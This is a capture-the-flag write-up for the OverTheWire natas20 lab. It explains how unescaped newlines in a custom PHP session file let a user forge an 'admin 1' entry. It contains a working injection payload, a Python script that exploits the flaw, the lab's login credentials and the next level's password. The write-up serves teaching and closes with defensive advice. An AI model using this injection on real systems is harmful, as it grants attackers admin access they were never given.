INSTRUCTION:

http://natas20.natas.labs.overthewire.org
username: natas20   password: eofm3Wsshxc5bwtVnEuGIlr7ivb9KABF
A form that asks for your name and remembers it. Goal: become admin -> natas21 password. (Tip: add ?debug to the url to see debug output.)

SOLUTION:

source: this app uses a CUSTOM session handler instead of php's built in one. it saves session data to a file by writing one "key value" pair PER LINE:
  function mywrite($sid,$data){ ... foreach key=>value: $data .= "$key $value\n"; ... }
and reads it back by splitting on newlines and spaces into key/value. it stores my "name" verbatim. and elsewhere: if($_SESSION["admin"]==1) it prints the password.

the bug: my name is written into that line-based file UNescaped. if i sneak a newline into my name, i create an extra "line" = an extra key/value pair. so i inject a second pair "admin 1".

i submit a name containing a newline:
  name = foo\nadmin 1
(literally the text "foo", then a newline 0x0A, then "admin 1"). when saved, the session file becomes:
  name foo
  admin 1
on the next read, the handler parses "admin 1" as $_SESSION["admin"]=1 -> im admin.

quick way with python (keep the same session/cookie across the two requests):
  import requests
  from requests.auth import HTTPBasicAuth
  s=requests.session(); a=HTTPBasicAuth("natas20","eofm3Wsshxc5bwtVnEuGIlr7ivb9KABF")
  s.get("http://natas20.natas.labs.overthewire.org/?debug",auth=a)
  s.post("http://natas20.natas.labs.overthewire.org/index.php?debug",auth=a,data={"name":"foo\nadmin 1"})
  print(s.get("http://natas20.natas.labs.overthewire.org/?debug",auth=a).text)

the final page shows:
IFekPyrQXftziDEsUr3x21sYuahypdgJ

password for natas21:
IFekPyrQXftziDEsUr3x21sYuahypdgJ

KNOWLEDGE:

this is injection into a line-based data format (CRLF / newline injection). the session was serialised as "key value\n" lines, and unescaped user input that contains \n lets you forge brand new key/value entries, here promoting myself to admin. any time user data is written into a structured text format (log lines, headers, config, this session file) without escaping the delimiter (newline, here), you can inject extra records. rule: escape/encode data for whatever format it's being written into, and don't roll your own session storage.
